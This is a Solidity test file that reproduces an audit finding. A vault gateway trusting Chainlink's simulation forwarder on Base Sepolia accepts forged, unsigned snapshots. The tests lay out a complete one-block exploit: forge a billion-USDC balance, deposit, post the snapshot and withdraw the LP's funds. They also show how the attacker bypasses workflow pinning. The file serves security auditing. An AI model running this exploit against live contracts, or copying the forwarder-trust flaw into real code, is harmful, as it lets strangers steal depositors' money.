// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {HyperCoreGateway} from "../../src/remote/HyperCoreGateway.sol";
import {CreReport, IKeystoneForwarder} from "../utils/CreReport.sol";
import {SimulationForwarder} from "../utils/SimulationForwarder.sol";
import {RemoteBase} from "./RemoteBase.sol";

/// @notice Audit finding 1 (.solidity-auditor/runs/20261223-030250/full-report.md): the gateway's CRE path is only as
///         safe as the forwarder it trusts. Chainlink's simulation forwarder delivers anyone's report, so a gateway
///         that trusts it takes its snapshot, and with it the vault's share price, from anyone.
/// @dev The forged-snapshot attack on the Base Sepolia shape of the system (RemoteBase). Chainlink's simulation
///      forwarder sits at its Base Sepolia address for anyone to call; each case sets the forwarder that RiskParams and
///      the gateway are deployed with.
abstract contract ForgedSnapshotBase is RemoteBase {
    /// @dev Chainlink's simulation forwarder on Base Sepolia (`creForwarder` in deployments/base-sepolia.json).
    address internal constant SIM_FORWARDER = 0x82300bd7c3958625581cc2F77bC6464dcEcDF3e5;
    /// @dev Any amount buys the attacker a share of the forged price.
    uint256 internal constant ATTACKER_DEPOSIT = 1000e6;
    /// @dev The hedge account's USDC on HyperCore as the forged snapshot reports it: a billion.
    int64 internal constant FORGED_ACCOUNT_VALUE = 1_000_000_000e6;
    /// @dev The same billion, as the vault counts it (`coreUsdc`, USDC 6 dec).
    uint256 internal constant FORGED_CORE_USDC = 1_000_000_000e6;

    address internal attacker = makeAddr("attacker");

    function setUp() public virtual override {
        creForwarder = _trustedForwarder(); // RemoteBase deploys RiskParams and the gateway with it
        super.setUp();
        vm.etch(SIM_FORWARDER, address(new SimulationForwarder()).code);
    }

    /// @dev The forwarder RiskParams and the gateway trust in this case.
    function _trustedForwarder() internal virtual returns (address);

    /// @dev The relayer's last snapshot, observed one block later, with a made-up HyperCore balance.
    function _forgedSnapshot() internal returns (HyperCoreGateway.Snapshot memory s) {
        _nextBlock(1);
        s = gateway.lastSnapshot();
        s.observedAt = uint64(vm.getBlockTimestamp());
        s.accountValue = FORGED_ACCOUNT_VALUE;
    }

    /// @dev Metadata that names no workflow anyone deployed.
    function _anyWorkflow() internal view returns (CreReport.Workflow memory) {
        return CreReport.Workflow({id: keccak256("any workflow"), name: bytes10("any name"), owner: attacker});
    }

    /// @dev `report` on the simulation forwarder from the current caller, with no signatures.
    function _reportThroughSimulationForwarder(HyperCoreGateway.Snapshot memory s, CreReport.Workflow memory w)
        internal
    {
        bytes memory raw = CreReport.encode(keccak256(abi.encode(s, w)), w, abi.encode(s));
        IKeystoneForwarder(SIM_FORWARDER).report(address(gateway), raw, "", new bytes[](0));
    }
}

/// @notice The live stack: DeployRemote.s.sol pins Chainlink's simulation forwarder in RiskParams and the gateway on
///         Base Sepolia, and `getForwarderAddress()` on both live contracts returns it.
contract TrustingTheSimulationForwarderTest is ForgedSnapshotBase {
    function _trustedForwarder() internal pure override returns (address) {
        return SIM_FORWARDER;
    }

    function test_strangerSetsTheSnapshotTheVaultPricesFrom() public {
        HyperCoreGateway.Snapshot memory forged = _forgedSnapshot();
        uint256 assetsBefore = vault.totalAssets();
        uint256 coreBefore = vault.coreUsdc();

        vm.expectEmit(address(gateway));
        emit HyperCoreGateway.SnapshotPosted(
            SIM_FORWARDER, forged.observedAt, forged.szi, FORGED_ACCOUNT_VALUE, forged.oraclePx, 0
        );
        vm.prank(attacker);
        _reportThroughSimulationForwarder(forged, _anyWorkflow());

        assertEq(
            gateway.lastSnapshot().accountValue, FORGED_ACCOUNT_VALUE, "the gateway serves the stranger's snapshot"
        );
        assertEq(vault.coreUsdc(), FORGED_CORE_USDC, "the vault counts the made-up balance as LP money");
        assertEq(vault.totalAssets(), assetsBefore - coreBefore + FORGED_CORE_USDC);
    }

    function test_strangerTakesTheLpsUsdc() public {
        uint256 lpShares = vault.balanceOf(lp);
        uint256 lpValueBefore = vault.previewRedeem(lpShares);
        usdc.mint(attacker, ATTACKER_DEPOSIT);
        HyperCoreGateway.Snapshot memory forged = _forgedSnapshot();

        // one block, no role, no signature: deposit, post the snapshot, withdraw at the price it sets
        vm.startPrank(attacker);
        usdc.approve(address(vault), ATTACKER_DEPOSIT);
        vault.deposit(ATTACKER_DEPOSIT, attacker);
        _reportThroughSimulationForwarder(forged, _anyWorkflow());
        vault.withdraw(vault.maxWithdraw(attacker), attacker, attacker);
        vm.stopPrank();

        // maxWithdraw rounds through shares, so 1 wei stays behind
        assertApproxEqAbs(
            usdc.balanceOf(attacker), LP_DEPOSIT + ATTACKER_DEPOSIT, 1, "the stranger takes all idle USDC"
        );
        assertLe(usdc.balanceOf(address(vault)), 1);

        _post(gateway.executedNonce()); // the relayer's next true snapshot: the price is back, the USDC is not
        assertLe(vault.maxWithdraw(lp), 1, "nothing left for the LP to withdraw");
        assertGe(lpValueBefore - vault.previewRedeem(lpShares), LP_DEPOSIT, "the LP lost at least the cash deposit");
    }

    function test_pinningTheWorkflowDoesNotHelp() public {
        vm.startPrank(owner);
        gateway.setExpectedAuthor(makeAddr("workflowOwner"));
        gateway.setExpectedWorkflowId(keccak256("seiz3 base-feed"));
        gateway.setExpectedWorkflowName("base-feed");
        vm.stopPrank();
        HyperCoreGateway.Snapshot memory forged = _forgedSnapshot();

        vm.prank(attacker);
        _reportThroughSimulationForwarder(forged, _anyWorkflow());
        assertNotEq(gateway.lastSnapshot().accountValue, FORGED_ACCOUNT_VALUE, "the pins refuse unknown metadata");

        // but the forwarder hands on whatever metadata its caller wrote, so the stranger writes in the pinned workflow
        CreReport.Workflow memory pinned = CreReport.Workflow({
            id: gateway.getExpectedWorkflowId(),
            name: gateway.getExpectedWorkflowName(),
            owner: gateway.getExpectedAuthor()
        });
        vm.prank(attacker);
        _reportThroughSimulationForwarder(forged, pinned);
        assertEq(gateway.lastSnapshot().accountValue, FORGED_ACCOUNT_VALUE, "and the gateway takes it");
    }
}
